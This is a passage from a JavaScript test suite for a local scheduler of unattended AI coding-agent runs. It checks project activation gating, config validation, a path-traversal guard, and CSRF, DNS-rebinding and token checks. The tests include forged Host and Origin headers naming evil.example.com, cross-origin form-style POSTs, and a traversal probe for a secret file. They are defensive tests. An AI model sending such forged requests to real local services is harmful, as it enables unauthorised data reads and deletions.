    message: { content: [{ type: 'image', source: { type: 'base64', media_type: 'image/png', data: secretPng } }] },
  }) + '\n');
  upsertSession(s.db, {
    id: 'escaped', filePath: secret, mtimeMs: Date.now(), sizeBytes: 10,
    cwd: '/tmp', cwdGuessed: false, project: 'x', gitBranch: '', version: '',
    entrypoint: 'cli', customTitle: '', aiTitle: '', firstPrompt: '',
    firstTs: '', lastTs: '', spanMs: 0, activeMs: 0, prompts: 0, models: {},
    tokIn: 0, tokOut: 0, tokCacheCreate: 0, tokCacheRead: 0, webSearches: 0, webFetches: 0,
  });

  assert.equal((await req(s.base(), 'GET', '/api/sessions/escaped/conversation')).status, 404);
  const imgRes = await req(s.base(), 'GET', '/api/sessions/escaped/image/3852901b-397e-4f95-a9e1-b31f783e5d16/0');
  assert.equal(imgRes.status, 404);
  assert.notEqual(imgRes.raw, secretPng, 'the secret bytes must never come back, whatever the status code');
  // The row itself is still listable (it is a legitimate cache entry) — only
  // reading the underlying file is refused. Confirms the 404 above is the
  // traversal guard, not merely "unknown id".
  assert.equal((await req(s.base(), 'GET', '/api/sessions/escaped')).status, 200);
});

test('projects: every route answers 501 with no engine wired — except the list', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  // 501, not 404: the routes exist, the engine behind them was not passed in. An
  // embedder calling createApp directly should be told the feature is absent
  // rather than that it typed the URL wrong.
  for (const [method, path, body] of [
    ['POST', '/api/projects', { path: '/x' }],
    ['POST', '/api/projects/discover', null],
    ['PUT', '/api/projects/abc', { state: 'active' }],
    ['DELETE', '/api/projects/abc', null],
    ['GET', '/api/projects/abc/ready', null],
    ['POST', '/api/projects/abc/poll', null],
  ]) {
    const r = await req(base(), method, path, body);
    assert.equal(r.status, 501, `${method} ${path}`);
  }

  // The list is the exception on purpose: the Projects tab has to render before
  // anything is registered, and a 501 here would mean it could not draw at all.
  const r = await req(base(), 'GET', '/api/projects');
  assert.equal(r.status, 200);
  assert.deepEqual(r.body.projects, []);
});

test('discovery registers pending only, and re-discovery never resurrects state', async (t) => {
  const declared = {
    '/roots/repoA': { autoLabel: 'unattended' },
    '/roots/repoB': { autoLabel: 'nightly' },
  };
  const p = await bootWithProjects({
    fsx: {
      readdir: async () => [
        { name: 'repoA', isDirectory: () => true },
        { name: 'repoB', isDirectory: () => true },
        { name: 'notes.md', isDirectory: () => false },
      ],
      readFile: async (path) => JSON.stringify(declared[dirname(path)]),
    },
  });
  t.after(() => p.close());
  await req(p.base(), 'PUT', '/api/settings', { projectRoots: '/roots' });

  let r = await req(p.base(), 'POST', '/api/projects/discover');
  assert.equal(r.status, 200);
  // Finding a repo is not consent to run it. If discovery could write anything
  // else, an agent that can write `.scheduler.json` could arrange for unattended
  // work to run on this machine — the one thing the airlock exists to prevent.
  assert.deepEqual(r.body.found.map((f) => f.project.state), ['pending', 'pending']);
  assert.deepEqual(r.body.found.map((f) => f.project.name).sort(), ['repoA', 'repoB']);

  // A human decides "not now" for one of them…
  const repoA = r.body.found.find((f) => f.project.name === 'repoA').project;
  r = await req(p.base(), 'PUT', `/api/projects/${repoA.id}`, { state: 'paused' });
  assert.equal(r.body.project.state, 'paused');

  // …and the next scan must not undo that. Re-discovery refreshes the
  // declaration and touches nothing else; if it wrote state, a background scan
  // would silently re-arm a project someone switched off.
  declared['/roots/repoA'] = { autoLabel: 'changed-label' };
  r = await req(p.base(), 'POST', '/api/projects/discover');
  const again = r.body.found.find((f) => f.project.id === repoA.id).project;
  assert.equal(again.state, 'paused', 'not back to pending, and certainly not active');
  assert.equal(again.config.autoLabel, 'changed-label', 'the declaration is refreshed, the state is not');
  const states = (await req(p.base(), 'GET', '/api/projects')).body.projects.map((x) => x.state).sort();
  assert.deepEqual(states, ['paused', 'pending'], 'no route made anything active');
});

test('discover with no projectRoots names the setting to fix', async (t) => {
  const p = await bootWithProjects();
  t.after(() => p.close());

  // Empty roots is the shipped default, so this is the first thing a new user
  // hits — an error that doesn't say where to look would strand them.
  const r = await req(p.base(), 'POST', '/api/projects/discover');
  assert.equal(r.status, 400);
  assert.match(r.body.error, /projectRoots/);
});

test('POST /api/projects registers pending — a payload cannot activate anything', async (t) => {
  const p = await bootWithProjects();
  t.after(() => p.close());
  const dir = repoDir({ autoLabel: 'unattended' });

  // The body asks for `active`. Registration is not activation: `state` is not
  // read from the body at all, so no single call can register-and-arm a repo.
  let r = await req(p.base(), 'POST', '/api/projects', { path: dir, state: 'active' });
  assert.equal(r.status, 201);
  assert.equal(r.body.project.state, 'pending');
  assert.deepEqual(r.body.errors, []);
  assert.equal(r.body.project.path, dir);

  // One repo, one registration — two rows would mean two leases and two job rows
  // for the same bead.
  r = await req(p.base(), 'POST', '/api/projects', { path: dir });
  assert.equal(r.status, 409);

  r = await req(p.base(), 'POST', '/api/projects', { path: join(dir, 'nope') });
  assert.equal(r.status, 400);
  r = await req(p.base(), 'POST', '/api/projects', {});
  assert.equal(r.status, 400);

  // A repo that has not declared itself is not a project. The message has to name
  // the file, because writing it is the entire fix.
  r = await req(p.base(), 'POST', '/api/projects', { path: repoDir(null) });
  assert.equal(r.status, 400);
  assert.match(r.body.error, /\.scheduler\.json/);
});

test('a config with no autoLabel registers, reports the error, and offers no beads', async (t) => {
  const p = await bootWithProjects({
    // bd has ready work to hand over. None of it may reach the client: a missing
    // autoLabel means "nothing is eligible", never "everything is".
    handlers: { ready: { stdout: JSON.stringify([bdReadyRow({ id: 'sp-1', labels: ['unattended'] })]) } },
  });
  t.after(() => p.close());

  let r = await req(p.base(), 'POST', '/api/projects', { path: repoDir({ enabled: true }) });
  assert.equal(r.status, 201, 'registering is still useful — the tab can then say what is wrong');
  assert.ok(r.body.errors.length);
  assert.match(r.body.project.configErrors.join(' '), /autoLabel/);

  r = await req(p.base(), 'GET', `/api/projects/${r.body.project.id}/ready`);
  assert.equal(r.status, 200);
  assert.deepEqual(r.body.beads, [], 'no opt-in label means no eligible work, not all of it');
  assert.equal(r.body.autoLabel, null);
  assert.match(r.body.reasons.join(' '), /autoLabel/, 'contributing nothing must never be silent');
});

test('a rejected permMode is not laundered clean by a later GET, by /ready, or by activation', async (t) => {
  const p = await bootWithProjects({
    handlers: { ready: { stdout: JSON.stringify([bdReadyRow({ id: 'sp-1', labels: ['unattended'] })]) } },
  });
  t.after(() => p.close());

  // The declaration is rejected: `permMode: "yolo"` is not a recognised mode.
  let r = await req(p.base(), 'POST', '/api/projects', {
    path: repoDir({ autoLabel: 'unattended', defaults: { permMode: 'yolo' } }),
  });
  assert.equal(r.status, 201);
  assert.match(r.body.errors.join(' '), /permMode/);
  assert.match(r.body.project.configErrors.join(' '), /permMode/);
  const id = r.body.project.id;

  // A later GET must still report it — this is the laundering this bug caused:
  // `config` was persisted with `permMode` already normalised to "default",
  // so a re-parse of the stored copy came back clean and the error vanished.
  r = await req(p.base(), 'GET', '/api/projects');
  const row = r.body.projects.find((x) => x.id === id);
  assert.match(row.configErrors.join(' '), /permMode/, 'the rejection must survive a stored round trip');

  // /ready must refuse rather than hand back the bead list.
  r = await req(p.base(), 'GET', `/api/projects/${id}/ready`);
  assert.equal(r.status, 200);
  assert.deepEqual(r.body.beads, [], 'a rejected declaration must offer no work, not "everything"');
  assert.match(r.body.reasons.join(' '), /permMode/);

  // Activating it and polling must leave it in `error`, not silently run under
  // the normalised-to-default permMode.
  r = await req(p.base(), 'PUT', `/api/projects/${id}`, { state: 'active' });
  assert.equal(r.status, 200);
  r = await req(p.base(), 'POST', `/api/projects/${id}/poll`);
  assert.equal(r.status, 200);
  assert.equal(getProject(p.db, id).state, 'error', 'a rejected config must never run work under a laundered default');
});

test('a malformed .scheduler.json is reported by its real reason, not a generic "missing autoLabel"', async (t) => {
  const p = await bootWithProjects();
  t.after(() => p.close());

  const r = await req(p.base(), 'POST', '/api/projects', { path: repoDir('{ "autoLabel": "unattended", }') });
  assert.equal(r.status, 201);
  assert.match(r.body.errors.join(' '), /not valid JSON/);
  assert.match(r.body.project.configErrors.join(' '), /not valid JSON/, 'storing {} would have re-validated to "must set autoLabel" instead');
});

test('PUT /api/projects/:id is the airlock: active|paused and nothing else', async (t) => {
  const p = await bootWithProjects();
  t.after(() => p.close());
  const proj = createProject(p.db, {
    name: 'repo', path: '/repo', state: 'pending', config: PROJECT_CONFIG, beadsDir: '/repo/.beads',
  });

  let r = await req(p.base(), 'PUT', `/api/projects/${proj.id}`, { state: 'active' });
  assert.equal(r.status, 200);
  assert.equal(r.body.project.state, 'active');
  r = await req(p.base(), 'PUT', `/api/projects/${proj.id}`, { state: 'paused' });
  assert.equal(r.status, 200);
  assert.equal(r.body.project.state, 'paused');

  // `pending` is discovery's word and `error` is the poller's. A client able to
  // write them could hide a broken project, or make an un-reviewed one look as
  // though it had been through the airlock.
  for (const body of [{ state: 'pending' }, { state: 'error' }, {}, { state: 'nonsense' }]) {
    r = await req(p.base(), 'PUT', `/api/projects/${proj.id}`, body);
    assert.equal(r.status, 400, JSON.stringify(body));
  }
  assert.equal(getProject(p.db, proj.id).state, 'paused', 'a rejected write changes nothing');

  r = await req(p.base(), 'PUT', '/api/projects/ghost', { state: 'active' });
  assert.equal(r.status, 404);
});

test('re-activation adopts the declaration as it is now — the only way a widened permMode is accepted', async (t) => {
  // Seen live: the poller refused `acceptEdits` → `auto` and told the owner to
  // pause and re-activate. They did, and nothing changed — a paused project is
  // not polled, and activation only flipped `state`, so the stored copy stayed
  // `acceptEdits` forever.
  const p = await bootWithProjects({ fsx: { readdir, readFile } });
  t.after(() => p.close());
  const dir = repoDir({ autoLabel: 'unattended', defaults: { permMode: 'acceptEdits' } });
  const proj = createProject(p.db, {
    name: 'repo', path: dir, state: 'active', beadsDir: '/repo/.beads',
    config: parseProjectConfig({ autoLabel: 'unattended', defaults: { permMode: 'acceptEdits' } }).config,
  });
  writeFileSync(join(dir, '.scheduler.json'), JSON.stringify({ autoLabel: 'unattended', defaults: { permMode: 'auto' } }));
  await p.projects.pollProject(proj.id);
  assert.match(p.projects.warningsFor(proj.id).join(' '), /was activated with "acceptEdits"/, 'precondition: the poller refused the widening');

  let r = await req(p.base(), 'PUT', `/api/projects/${proj.id}`, { state: 'paused' });
  assert.equal(r.status, 200);
  assert.equal(getProject(p.db, proj.id).config.defaults.permMode, 'acceptEdits', 'pausing accepts nothing');

  r = await req(p.base(), 'PUT', `/api/projects/${proj.id}`, { state: 'active' });
  assert.equal(r.status, 200);
  assert.equal(getProject(p.db, proj.id).config.defaults.permMode, 'auto', 'the human re-activated it: the file as written now is what they approved');
  assert.equal(r.body.project.state, 'active');
  // Seen live: the widening landed but the refusal stayed on screen until the
  // next poll, telling the owner to do again what they had just done.
  assert.deepEqual(r.body.warnings.filter((w) => /permMode/.test(w)), [], 'the refusal is answered, so it goes');
  const listed = (await req(p.base(), 'GET', '/api/projects')).body.projects.find((x) => x.id === proj.id);
  assert.deepEqual(listed.warnings.filter((w) => /permMode/.test(w)), []);

  // A declaration that has since become invalid is stored as rejected, not
  // silently kept as the last good copy.
  writeFileSync(join(dir, '.scheduler.json'), '{ "autoLabel": "unattended", }');
  r = await req(p.base(), 'PUT', `/api/projects/${proj.id}`, { state: 'active' });
  assert.equal(r.status, 200);
  assert.match(r.body.project.configErrors.join(' '), /not valid JSON/);
});

test('GET /api/projects carries bd version, roots, pollSec and the audit note', async (t) => {
  const p = await bootWithProjects();
  t.after(() => p.close());
  await req(p.base(), 'PUT', '/api/settings', { projectRoots: '/roots/one\n/roots/two', beadsPollSec: 120 });

  const r = await req(p.base(), 'GET', '/api/projects');
  // Which bd we are talking to is a fact the tab has to show: bd shipped a
  // breaking change inside a year, so "some bd on PATH" is not an answer.
  assert.equal(r.body.bd.version, BD_VERSION);
  assert.equal(r.body.bd.error, null);
  assert.deepEqual(r.body.roots, ['/roots/one', '/roots/two']);
  assert.equal(r.body.pollSec, 120, 'the live interval, not the default');
  // Decision (b): `bd close` appends to a git-tracked `interactions.jsonl` and
  // that cannot be suppressed. The tab is required to say so up front, so the API
  // has to supply the words — a completed task must not look like the scheduler
  // went rogue in someone's repo.
  assert.ok(r.body.auditNote.length);
  assert.match(r.body.auditNote, /interactions\.jsonl/);
});

test(':id/ready returns our normalised shape and filters to autoLabel', async (t) => {
  const p = await bootWithProjects({
    handlers: {
      // The label filter is repeated in JS on top of `bd --label`, so this fake
      // hands back everything and the filtering under test is ours.
      ready: { stdout: JSON.stringify([
        bdReadyRow({ id: 'sp-bare' }), // measured 1.1.0: NO `labels` key at all
        bdReadyRow({ id: 'sp-other', labels: ['docs'] }),
        bdReadyRow({ id: 'sp-ok', labels: ['unattended'] }),
      ]) },
    },
  });
  t.after(() => p.close());
  const proj = createProject(p.db, {
    name: 'repo', path: '/repo', state: 'active', config: PROJECT_CONFIG, beadsDir: '/repo/.beads',
  });

  const r = await req(p.base(), 'GET', `/api/projects/${proj.id}/ready`);
  assert.equal(r.status, 200);
  // `sp-bare` is the trap: `labels.includes(...)` on a row with no labels key
  // throws, and that filter is the gate deciding what may run unattended — so it
  // must exclude the row, not blow up the request.
  assert.deepEqual(r.body.beads.map((b) => b.id), ['sp-ok']);
  assert.equal(r.body.beads[0].type, 'task', 'our shape — bd calls this issue_type');
  assert.ok(!('issue_type' in r.body.beads[0]), 'bd\'s shape must not leak past the adapter');
  assert.deepEqual(r.body.beads[0].labels, ['unattended']);
  assert.equal(r.body.autoLabel, 'unattended');
  assert.equal(r.body.busy, false);
});

test('a busy beads database is reported as busy, not as broken', async (t) => {
  const p = await bootWithProjects({ handlers: { where: { timeout: true } } });
  t.after(() => p.close());
  const proj = createProject(p.db, {
    name: 'repo', path: '/repo', state: 'active', config: PROJECT_CONFIG, beadsDir: '/repo/.beads',
  });

  const r = await req(p.base(), 'GET', `/api/projects/${proj.id}/ready`);
  // Contention is the common case — a human running bd in the same repo. A 4xx/5xx
  // here would show a working repo as failing every time someone opened a terminal.
  assert.equal(r.status, 200);
  assert.equal(r.body.busy, true);
  assert.ok(r.body.reasons.length, 'and it says so rather than looking empty');
  assert.deepEqual(r.body.beads, []);
  assert.equal(getProject(p.db, proj.id).state, 'active', 'busy must never latch a project into error');
});

test('a real bd failure on ready is a 502, not an empty list', async (t) => {
  const p = await bootWithProjects({
    // `where` is fine, so the project is healthy and this is bd genuinely failing
    // — distinct from busy, and it must not be dressed up as "nothing is ready".
    handlers: { ready: { code: 1, stderr: 'Error: database is corrupt\n' } },
  });
  t.after(() => p.close());
  const proj = createProject(p.db, {
    name: 'repo', path: '/repo', state: 'active', config: PROJECT_CONFIG, beadsDir: '/repo/.beads',
  });

  const r = await req(p.base(), 'GET', `/api/projects/${proj.id}/ready`);
  assert.equal(r.status, 502);
  assert.match(r.body.error, /corrupt/);
});

test('DELETE refuses while a bead is leased, and force overrides', async (t) => {
  const p = await bootWithProjects();
  t.after(() => p.close());
  const proj = createProject(p.db, {
    name: 'repo', path: '/repo', state: 'active', config: PROJECT_CONFIG, beadsDir: '/repo/.beads',
  });
  acquireLease(p.db, { projectId: proj.id, beadId: 'sp-1' });

  // A held lease means a bead of this project is running right now. Silently
  // un-registering would orphan that run — so name it and let the human decide.
  let r = await req(p.base(), 'DELETE', `/api/projects/${proj.id}`);
  assert.equal(r.status, 409);
  assert.deepEqual(r.body.held, ['sp-1']);
  assert.ok(getProject(p.db, proj.id), 'the refusal changed nothing');

  r = await req(p.base(), 'DELETE', `/api/projects/${proj.id}`, { force: true });
  assert.equal(r.status, 200);
  assert.equal(getProject(p.db, proj.id), null);
  assert.deepEqual((await req(p.base(), 'GET', '/api/projects')).body.projects, []);
});

test('DELETE clears the bead job rows it materialised rather than orphaning them', async (t) => {
  // The real claude extension builds this run, so it needs what production
  // has: a git identity and common dir, and the hooks activation copied.
  const p = await bootWithProjects({
    worktrees: {
      ensure: async (pr, { root, beadId }) => { const path = join(root, `${pr.name}--${beadId}`); mkdirSync(path, { recursive: true }); return { path, created: true }; },
      remove: async () => ({ removed: true }),
      identity: async () => ({ name: null, email: null, leakCheckEmail: null }),
      commonDir: async () => '/repo/.git',
    },
    handlers: {
      ready: { stdout: JSON.stringify([bdReadyRow({ id: 'sp-1', labels: ['unattended'] })]) },
      show: { stdout: JSON.stringify([bdReadyRow({ id: 'sp-1', labels: ['unattended'] })]) },
      update: { stdout: JSON.stringify([bdReadyRow({ id: 'sp-1', assignee: 'scheduler' })]) },
    },
  });
  t.after(() => p.close());
  const proj = createProject(p.db, {
    name: 'repo', path: '/repo', state: 'active', config: PROJECT_CONFIG, beadsDir: '/repo/.beads',
  });
  installRunHooks(proj);
  approveGuards(guardStatus().digest);

  let r = await req(p.base(), 'POST', `/api/projects/${proj.id}/poll`);
  assert.equal(r.status, 200);
  assert.equal(r.body.started.length, 1, 'an active project really does materialise a job');
  assert.equal(listJobsByProject(p.db, proj.id).length, 1);

  // §4a.7 keeps one job row per bead across runs so learned cost accumulates,
  // which is exactly why un-registering has to clear them deliberately —
  // otherwise the Jobs list keeps rows pointing at a project id that no longer
  // resolves, and nothing will ever tidy them up.
  r = await req(p.base(), 'DELETE', `/api/projects/${proj.id}`, { force: true });
  assert.equal(r.status, 200);
  assert.equal(r.body.removedJobs, 1, 'and it reports what it removed');
  assert.deepEqual(listJobsByProject(p.db, proj.id), []);
  assert.deepEqual((await req(p.base(), 'GET', '/api/jobs')).body.jobs, []);
});

test('polling a pending project does nothing and says why', async (t) => {
  const p = await bootWithProjects({
    // There is eligible, labelled, ready work waiting. It must still not run.
    handlers: {
      ready: { stdout: JSON.stringify([bdReadyRow({ id: 'sp-1', labels: ['unattended'] })]) },
      show: { stdout: JSON.stringify([bdReadyRow({ id: 'sp-1', labels: ['unattended'] })]) },
      update: { stdout: JSON.stringify([bdReadyRow({ id: 'sp-1', assignee: 'scheduler' })]) },
    },
  });
  t.after(() => p.close());
  const proj = createProject(p.db, {
    name: 'repo', path: '/repo', state: 'pending', config: PROJECT_CONFIG, beadsDir: '/repo/.beads',
  });

  const r = await req(p.base(), 'POST', `/api/projects/${proj.id}/poll`);
  assert.equal(r.status, 200);
  assert.equal(r.body.skipped, true);
  assert.match(r.body.reasons.join(' '), /activate/, 'the reason is the fix');
  assert.deepEqual(r.body.started, []);
  // Poll-now is a human clicking a button, so it is allowed to start runs on an
  // *active* project — but it must not be a back door around activation.
  assert.equal(p.spawnFn.calls.length, 0);
  assert.equal(getProject(p.db, proj.id).state, 'pending', 'and it activates nothing as a side effect');
  assert.equal((await req(p.base(), 'GET', '/api/runs')).body.runs.length, 0);

  const missing = await req(p.base(), 'POST', '/api/projects/ghost/poll');
  assert.equal(missing.status, 404);
});

test('settings: task-source keys round-trip and reject a worktreeRoot inside a repo', async (t) => {
  const p = await bootWithProjects();
  t.after(() => p.close());

  let r = await req(p.base(), 'PUT', '/api/settings', {
    projectRoots: '/roots/a\n/roots/b',
    beadsPollSec: 300,
    bdPath: '/opt/homebrew/bin/bd',
    worktreeRoot: '/tmp/cs-worktrees',
  });
  assert.equal(r.status, 200);
  r = await req(p.base(), 'GET', '/api/settings');
  assert.equal(r.body.projectRoots, '/roots/a\n/roots/b');
  assert.equal(r.body.beadsPollSec, 300);
  assert.equal(r.body.bdPath, '/opt/homebrew/bin/bd', 'which binary we talk to is pinned, not looked up');
  assert.equal(r.body.worktreeRoot, '/tmp/cs-worktrees');

  // Every poll is a blocking bd call per project, so the floor is not the
  // client's to lower — and an interval past an hour is not a poller.
  for (const bad of [5, 4000, 'often']) {
    r = await req(p.base(), 'PUT', '/api/settings', { beadsPollSec: bad });
    assert.equal(r.status, 400, String(bad));
  }
  assert.equal((await req(p.base(), 'GET', '/api/settings')).body.beadsPollSec, 300, 'a rejected write changes nothing');

  // The spike measured this: a worktree created under the primary checkout shows
  // up as `?? .worktrees/` in the human's `git status` — littering the very
  // checkout the worktree exists to keep clean.
  createProject(p.db, { name: 'repo', path: '/repo', state: 'active', config: PROJECT_CONFIG });
  r = await req(p.base(), 'PUT', '/api/settings', { worktreeRoot: '/repo/.worktrees' });
  assert.equal(r.status, 400);
  assert.match(r.body.errors.join(' '), /outside every registered repo/);
  assert.equal((await req(p.base(), 'GET', '/api/settings')).body.worktreeRoot, '/tmp/cs-worktrees');
});

test('clearing worktreeRoot is refused and writes nothing', async (t) => {
  const p = await bootWithProjects();
  t.after(() => p.close());

  // Refused when no explicit setting has been stored yet.
  let r = await req(p.base(), 'PUT', '/api/settings', { worktreeRoot: '' });
  assert.equal(r.status, 400);
  assert.equal(getSetting(p.db, 'worktreeRoot', null), null, 'writes nothing on refusal');

  // Refused once a custom worktreeRoot is stored, leaving the stored value intact.
  r = await req(p.base(), 'PUT', '/api/settings', { worktreeRoot: '/tmp/cs-worktrees' });
  assert.equal(r.status, 200);
  for (const empty of ['', '   ', null]) {
    r = await req(p.base(), 'PUT', '/api/settings', { worktreeRoot: empty });
    assert.equal(r.status, 400, JSON.stringify(empty));
    assert.equal((await req(p.base(), 'GET', '/api/settings')).body.worktreeRoot, '/tmp/cs-worktrees');
    assert.equal(getSetting(p.db, 'worktreeRoot', null), '/tmp/cs-worktrees');
  }
});

test('PUT /api/settings validates every section before prompting or writing anything', async (t) => {
  const { server, base, approval, db, projects } = await bootGated({ ok: true });
  t.after(() => server.close());
  let restarted = 0;
  projects.restart = () => { restarted++; };

  // Seed baseline values so we can verify zero partial writes across all sections.
  setSetting(db, 'worktreeRoot', '/tmp/wt-keep');
  setSetting(db, 'usagePollSec', 180);
  setSetting(db, 'beadsPollSec', 60);
  setSetting(db, 'bdPath', 'bd');
  setSetting(db, 'softGraceMs', 120_000);
  setSetting(db, 'maxConcurrent', 2);

  // Case 1: invalid empty worktreeRoot alongside valid earlier settings (no executable change).
  let r = await req(base(), 'PUT', '/api/settings', {
    usagePollSec: 300,
    usageShow: 'compact',
    usageWarnPct: 70,
    usageCritPct: 90,
    reserveFiveHourPct: 70,
    budgetGuard: false,
    extensions: { claude: { maxConcurrent: 4 } },
    beadsPollSec: 120,
    projectRoots: '/tmp/r',
    worktreeRoot: '',
    softGraceMs: 45_000,
    paused: false,
  });
  assert.equal(r.status, 400);
  assert.equal(approval.asked.length, 0);
  assert.equal(restarted, 0);
  assert.equal(getSetting(db, 'usagePollSec', null), '180');
  assert.equal(getSetting(db, 'usageShow', null), null);
  assert.equal(getSetting(db, 'usageWarnPct', null), null);
  assert.equal(getSetting(db, 'reserveFiveHourPct', null), null);
  assert.equal(getSetting(db, 'budgetGuard', null), null);
  assert.equal(getSetting(db, 'maxConcurrent', null), '2');
  assert.equal(getSetting(db, 'beadsPollSec', null), '60');
  assert.equal(getSetting(db, 'projectRoots', null), null);
  assert.equal(getSetting(db, 'worktreeRoot', null), '/tmp/wt-keep');
  assert.equal(getSetting(db, 'softGraceMs', null), '120000');
  assert.equal(getSetting(db, 'pauseMode', 'hold'), 'hold');

  // Case 2: invalid empty worktreeRoot alongside executable change — must fail before approve().
  r = await req(base(), 'PUT', '/api/settings', {
    usagePollSec: 300,
    extensions: { claude: { maxConcurrent: 4 } },
    beadsPollSec: 120,
    bdPath: '/other/bd',
    worktreeRoot: '',
  });
  assert.equal(r.status, 400);
  assert.equal(approval.asked.length, 0, 'invalid request must fail before prompting for executable approval');
  assert.equal(restarted, 0);
  assert.equal(getSetting(db, 'usagePollSec', null), '180');
  assert.equal(getSetting(db, 'maxConcurrent', null), '2');
  assert.equal(getSetting(db, 'beadsPollSec', null), '60');
  assert.equal(getSetting(db, 'bdPath', null), 'bd');
  assert.equal(getSetting(db, 'worktreeRoot', null), '/tmp/wt-keep');

  // Case 3: trailing softGraceMs out of range alongside valid Task-sources + executable change.
  r = await req(base(), 'PUT', '/api/settings', {
    beadsPollSec: 120,
    projectRoots: '/tmp/r',
    bdPath: '/other/bd',
    worktreeRoot: '/tmp/wt-new',
    softGraceMs: 500,
  });
  assert.equal(r.status, 400);
  assert.equal(approval.asked.length, 0, 'trailing validation failure must still run before approval');
  assert.equal(restarted, 0);
  assert.equal(getSetting(db, 'beadsPollSec', null), '60');
  assert.equal(getSetting(db, 'projectRoots', null), null);
  assert.equal(getSetting(db, 'bdPath', null), 'bd');
  assert.equal(getSetting(db, 'worktreeRoot', null), '/tmp/wt-keep');
  assert.equal(getSetting(db, 'softGraceMs', null), '120000');
});

// ---------------- local-only guards (M5 §5.6)
//
// These exist because the hole was *exploited*, not imagined: against a dev
// server, a cross-origin form-style POST to /api/cleanup returned 200 and
// deleted two real jobs, and a GET with a foreign Host leaked /api/settings.
// `req()` always sets Content-Type and fetch always sets a correct Host, so
// every other test in this file is proof the guards don't obstruct the app —
// these are the proofs they obstruct an attacker.

test('CSRF: a cross-origin form-style POST cannot reach a destructive route', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  await req(base(), 'POST', '/api/jobs', jobPayload({ name: 'canary' }));
  assert.equal((await req(base(), 'GET', '/api/jobs')).body.jobs.length, 1);

  // Exactly what a <form method=post> on any page the user visits can send.
  // /api/cleanup needs no body at all, so refusing to parse one is not a
  // defence — the header is what a form cannot forge.
  for (const ct of ['text/plain;charset=UTF-8', 'application/x-www-form-urlencoded', 'multipart/form-data']) {
    const res = await fetch(base() + '/api/cleanup', {
      method: 'POST', headers: { 'Content-Type': ct }, body: 'ignored=1',
    });
    assert.equal(res.status, 415, ct);
  }
  assert.equal((await req(base(), 'GET', '/api/jobs')).body.jobs.length, 1, 'the job survives');

  // A missing Content-Type is refused for the same reason.
  assert.equal((await fetch(base() + '/api/cleanup', { method: 'POST' })).status, 415);
  assert.equal((await req(base(), 'GET', '/api/jobs')).body.jobs.length, 1);

  // And the honest control: the app's own call still works, so the guard is
  // discriminating between callers rather than just breaking the route.
  assert.equal((await req(base(), 'POST', '/api/cleanup')).status, 200);
  assert.equal((await req(base(), 'GET', '/api/jobs')).body.jobs.length, 0);
});

// node's fetch silently drops a manually-set Host (it is a forbidden header in
// undici), so a header-based guard cannot be tested through it — the request
// would arrive with a correct Host and pass for the wrong reason. Raw http
// sends exactly the bytes we ask it to, which is the whole point here.
function rawReq(port, { method = 'GET', path = '/', headers = {}, body } = {}) {
  return new Promise((resolve, reject) => {
    const req = httpRequest({ host: '127.0.0.1', port, method, path, headers }, (res) => {
      let text = '';
      res.on('data', (c) => { text += c; });
      res.on('end', () => {
        let parsed = null;
        try { parsed = text ? JSON.parse(text) : null; } catch { /* html/plaintext */ }
        resolve({ status: res.statusCode, body: parsed, raw: text });
      });
    });
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });
}

test('rebinding: a foreign Host or Origin is refused, on reads as well as writes', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());
  const port = server.address().port;

  // GET is included on purpose. Reading is the entire payoff of DNS rebinding —
  // M5 adds a route that serves every word the user has typed into Claude Code.
  for (const path of ['/api/settings', '/api/jobs', '/']) {
    const r = await rawReq(port, { path, headers: { Host: 'evil.example.com' } });
    assert.equal(r.status, 403, path);
    assert.match(r.body.error, /loopback Host/);
  }

  // A correct Host but a foreign Origin is still cross-origin.
  let r = await rawReq(port, {
    method: 'POST', path: '/api/jobs',
    headers: { Host: `127.0.0.1:${port}`, 'Content-Type': 'application/json', Origin: 'http://evil.example.com' },
    body: JSON.stringify(jobPayload()),
  });
  assert.equal(r.status, 403);
  assert.match(r.body.error, /cross-origin/);
  assert.equal((await req(base(), 'GET', '/api/jobs')).body.jobs.length, 0, 'nothing was created');

  // `null` is what a sandboxed iframe sends, so it is not a free pass.
  r = await rawReq(port, {
    method: 'POST', path: '/api/jobs',
    headers: { Host: `127.0.0.1:${port}`, 'Content-Type': 'application/json', Origin: 'null' },
    body: '{}',
  });
  assert.equal(r.status, 403);
});

test('the guards accept every name a human might browse to', async (t) => {
  const { server } = await boot();
  t.after(() => server.close());
  const port = server.address().port;

  // localhost and [::1] are as legitimate as 127.0.0.1, and the port must not
  // matter. `[::1]:port` also pins the parse: splitting on the first colon
  // would cut an IPv6 literal in half and lock the user out of their own app.
  // The token rides along here too: these assert the *host* guard lets the
  // request through, which is only observable once auth also succeeds.
  const auth = { Authorization: `Bearer ${currentToken}` };
  for (const host of [`127.0.0.1:${port}`, `localhost:${port}`, `[::1]:${port}`, 'localhost', 'LOCALHOST']) {
    const r = await rawReq(port, { path: '/api/settings', headers: { Host: host, ...auth } });
    assert.equal(r.status, 200, host);
  }
  for (const origin of [`http://localhost:${port}`, `http://127.0.0.1:${port}`, `http://[::1]:${port}`]) {
    const r = await rawReq(port, {
      method: 'PUT', path: '/api/pause',
      headers: { Host: `127.0.0.1:${port}`, 'Content-Type': 'application/json', Origin: origin, ...auth },
      body: JSON.stringify({ mode: 'off' }),
    });
    assert.equal(r.status, 200, origin);
  }
});

// ---------------- the capability token (Layer 1)

test('every /api route requires the token, and the static shell does not', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  // Enumerated from the source rather than hand-listed, so a route added later
  // cannot silently ship unauthenticated — the failure mode this test exists for
  // is the NEXT route somebody writes.
  const src = readFileSync(new URL('../server.js', import.meta.url), 'utf8');
  const routes = [...src.matchAll(/app\.(get|post|put|patch|delete)\('(\/api[^']*)'/g)]
    .map((m) => ({ method: m[1].toUpperCase(), path: m[2] }));
  assert.ok(routes.length >= 38, `expected the real route table, got ${routes.length}`);

  for (const r of routes) {
    // Any :param becomes a value that would 404 *after* auth, never before, so a
    // 401 here can only come from the token check.
    const path = r.path.replace(/:[A-Za-z]+/g, 'nonexistent');
    const res = await fetch(base() + path, {
      method: r.method,
      headers: { 'Content-Type': 'application/json' },
      body: ['POST', 'PUT', 'PATCH', 'DELETE'].includes(r.method) ? '{}' : undefined,
    });
    assert.equal(res.status, 401, `${r.method} ${path} must require the token`);
    assert.equal((await res.json()).code, 'token_invalid', `${r.method} ${path} code`);
  }

  // The shell carries no data and must load, so the page can say it has no key
